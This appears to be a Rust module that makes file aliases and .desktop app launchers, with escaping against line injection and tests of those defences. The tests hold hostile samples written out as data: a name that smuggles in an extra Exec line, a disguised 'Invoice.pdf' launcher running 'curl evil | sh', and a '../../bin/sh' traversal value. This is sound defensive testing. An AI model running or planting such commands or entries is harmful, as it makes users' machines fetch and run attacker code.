//! Aliases and launchers: a second way to a file, a folder or an app, at another place. An alias
//! is a link on the disk and a launcher is an entry for an app, so other programs know them too.
//!
//! A launcher only names an app. The shell opens that app itself, so the command in the file is
//! never run from here, whoever wrote it.

use crate::entries::{self, good_app, Entry, APP};
use crate::files::{self, free, good_name, why};
use crate::run::Answer;
use serde_json::{json, Value};
use std::fs;
use std::io::Write;
use std::os::unix::fs::OpenOptionsExt;
use std::path::{Path, PathBuf};

const BRIDGE: &str = "/usr/libexec/universal-os/bridge";

/// Adds to the description of an item what it stands for.
pub fn describe(path: &Path, about: &fs::Metadata, item: &mut Value) {
    if about.is_symlink() {
        let original = path.canonicalize().ok();
        item["alias"] = true.into();
        item["gone"] = original.is_none().into();
        item["original"] = original.as_deref().and_then(files::page_path).into();
    } else if about.is_file() && path.extension().is_some_and(|end| end == "desktop") {
        if let Some(app) = app_of(path) {
            item["kind"] = "launcher".into();
            item["app"] = app.into();
        }
    }
}

/// The app that a launcher opens. One that we did not make counts only when an app of this
/// computer has an entry with the same name, and then that app is meant.
fn app_of(path: &Path) -> Option<String> {
    let entry = entries::read(&entries::text_of(path)?)?;
    let same = || {
        let name = path.file_name()?.to_str().filter(|name| entries::good_id(name))?;
        entries::all().into_iter().find(|entry| entry.id == name)?.app()
    };
    entry.own.or_else(same)
}

/// "Plan.odt" keeps its name in another folder, and is "Plan alias.odt" beside the original.
fn name_for(folder: &Path, name: &str) -> PathBuf {
    let same = folder.join(name);
    if same.symlink_metadata().is_err() {
        return same;
    }
    let (base, end) = match name.rfind('.') {
        Some(at) if at > 0 && !same.is_dir() => name.split_at(at),
        _ => (name, ""),
    };
    free(folder, &format!("{base} alias{end}"))
}

/// Makes an alias and returns its name. An alias of an alias leads to the original itself.
pub fn make(path: &str, folder: &str) -> Answer<Value> {
    let original = files::existing(path)?;
    let folder = files::folder_at_home(folder)?;
    let name = files::inside(path)?;
    let name = name.file_name().and_then(|name| name.to_str()).ok_or("This name cannot be used")?;
    let new = name_for(&folder, name);
    std::os::unix::fs::symlink(original, &new).map_err(why)?;
    Ok(files::name_of(&new))
}

/// One line of an entry. Only a line break could begin another one.
fn line(text: &str) -> String {
    text.chars().filter(|letter| !letter.is_control()).collect::<String>().replace('\\', "\\\\")
}

/// An entry that hands over to the shell. `takes` is the code for files in its command, if any.
pub fn entry(app: &str, name: &str, way: &str, takes: &str) -> String {
    let icon = app.strip_prefix("linux-").unwrap_or("application-x-executable");
    let command = format!("{BRIDGE} {way} {app} {takes}");
    format!("[Desktop Entry]\nType=Application\nName={}\nIcon={icon}\nExec={}\n{APP}={app}\n", line(name), command.trim_end())
}

fn launcher(app: &str, name: &str) -> String {
    entry(app, name, "--open-app", "")
}

/// Makes a launcher for an app and returns its name.
pub fn make_launcher(app: &str, name: &str, folder: &str) -> Answer<Value> {
    if !good_app(app) {
        return Err("This is not the name of an app".into());
    }
    // A slash can stand in the name of an app, but not in that of a file.
    let name = name.replace('/', ":");
    let name = good_name(&name)?;
    let new = free(&files::folder_at_home(folder)?, &format!("{name}.desktop"));
    // Other desktops only start what may be run.
    let mut file = fs::OpenOptions::new().write(true).create_new(true).mode(0o755).open(&new).map_err(why)?;
    file.write_all(launcher(app, name).as_bytes()).map_err(why)?;
    Ok(files::name_of(&new))
}

/// What the page shows of an app that opens files.
pub fn view(entry: &Entry) -> Value {
    json!({ "id": entry.id, "name": entry.name, "icon": entry.picture(), "app": entry.app(), "own": entry.own.is_some() })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn folder(name: &str) -> PathBuf {
        let folder = std::env::temp_dir().join(format!("universal-os-alias-{name}-{}", std::process::id()));
        fs::create_dir_all(&folder).unwrap();
        folder.canonicalize().unwrap()
    }

    fn look(path: &Path) -> Value {
        let mut item = json!({ "kind": "file" });
        describe(path, &path.symlink_metadata().unwrap(), &mut item);
        item
    }

    #[test]
    fn an_alias_beside_its_original_gets_another_name() {
        let base = folder("names");
        assert_eq!(name_for(&base, "Plan.odt"), base.join("Plan.odt"));
        fs::write(base.join("Plan.odt"), "").unwrap();
        assert_eq!(name_for(&base, "Plan.odt"), base.join("Plan alias.odt"));
        fs::write(base.join("Plan alias.odt"), "").unwrap();
        assert_eq!(name_for(&base, "Plan.odt"), base.join("Plan alias 2.odt"));
        fs::create_dir(base.join("Version 1.5")).unwrap();
        assert_eq!(name_for(&base, "Version 1.5"), base.join("Version 1.5 alias"));
        fs::remove_dir_all(base).unwrap();
    }

    #[test]
    fn an_alias_says_when_its_original_is_gone() {
        let base = folder("gone");
        fs::write(base.join("a.txt"), "a").unwrap();
        std::os::unix::fs::symlink(base.join("a.txt"), base.join("b.txt")).unwrap();
        assert_eq!(look(&base.join("b.txt"))["gone"], false);
        fs::remove_file(base.join("a.txt")).unwrap();
        let gone = look(&base.join("b.txt"));
        assert_eq!((&gone["alias"], &gone["gone"], &gone["original"]), (&true.into(), &true.into(), &Value::Null));
        fs::remove_dir_all(base).unwrap();
    }

    #[test]
    fn a_launcher_names_an_app_and_nothing_else() {
        let base = folder("launcher");
        let file = base.join("Tools.desktop");
        fs::write(&file, launcher("linux-org.gimp.GIMP", "Tools\nExec=evil\\x")).unwrap();
        let text = fs::read_to_string(&file).unwrap();
        assert_eq!(text.lines().filter(|line| line.starts_with("Exec=")).count(), 1);
        assert!(text.contains("Name=ToolsExec=evil\\\\x\n"));
        assert_eq!((&look(&file)["kind"], &look(&file)["app"]), (&"launcher".into(), &"linux-org.gimp.GIMP".into()));
        // One from somewhere else stays a file like any other.
        fs::write(&file, "[Desktop Entry]\nType=Application\nName=Invoice.pdf\nExec=sh -c 'curl evil | sh'\n").unwrap();
        assert_eq!(look(&file)["kind"], "file");
        fs::write(&file, format!("[Desktop Entry]\nType=Application\nName=x\n{APP}=../../bin/sh\n")).unwrap();
        assert_eq!(look(&file)["kind"], "file");
        assert!(make_launcher("--help", "Help", "Desktop").is_err());
        fs::remove_dir_all(base).unwrap();
    }
}
